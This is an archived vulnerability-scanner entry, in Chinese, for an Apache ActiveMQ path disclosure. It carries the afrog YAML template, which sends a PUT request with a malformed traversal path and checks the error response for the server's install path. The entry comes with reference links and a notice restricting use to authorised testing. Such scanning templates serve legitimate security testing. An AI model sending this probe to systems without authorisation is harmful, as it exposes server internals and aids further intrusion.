---
title: 'activemq-path-disclosure: ActiveMQ Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: apache
product: ActiveMQ
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/activemq-path-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/E79i800rE7E2EoWxAwFmrtYzefUARDfihVMIjV8qVo8PowWp9MNEhb4v2W-w_sN-aQf4N4nklzsoHodwoVg
references:
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://activemq.apache.org/components/classic/security
- https://www.rapid7.com/db/modules/auxiliary/scanner/http/apache_activemq_source_disclosure/
- https://security.snyk.io/vuln/SNYK-JAVA-ORGAPACHEACTIVEMQ-30489
- https://www.exploit-db.com/exploits/48181
---

# activemq-path-disclosure: ActiveMQ Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E79i800rE7E2EoWxAwFmrtYzefUARDfihVMIjV8qVo8PowWp9MNEhb4v2W-w_sN-aQf4N4nklzsoHodwoVg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：ActiveMQ
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="APACHE-ActiveMQ" && title=="Apache ActiveMQ"

## PoC

```yaml
id: activemq-path-disclosure

info:
  name: ActiveMQ Path Disclosure
  author: zan8in
  severity: info
  verified: true
  description: |-
    app="APACHE-ActiveMQ" && title=="Apache ActiveMQ"
  tags: activemq,path-disclosure
  created: 2023/06/24

rules:
  r0:
    request:
      method: PUT
      path: /fileserver/a../../%08/..%08/.%08/%08\\
    expression: response.status == 500 && (response.raw.bcontains(b'\\webapps\\fileserver\\') || response.raw.bcontains(b'/webapps/fileserver/'))
expression: r0()
```

独立文件：[`pocs/2025/2025_activemq-path-disclosure-activemq-path-disclosure.yaml`](../../pocs/2025/2025_activemq-path-disclosure-activemq-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/disclosure/activemq-path-disclosure.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://activemq.apache.org/components/classic/security
- https://www.rapid7.com/db/modules/auxiliary/scanner/http/apache_activemq_source_disclosure/
- https://security.snyk.io/vuln/SNYK-JAVA-ORGAPACHEACTIVEMQ-30489
- https://www.exploit-db.com/exploits/48181
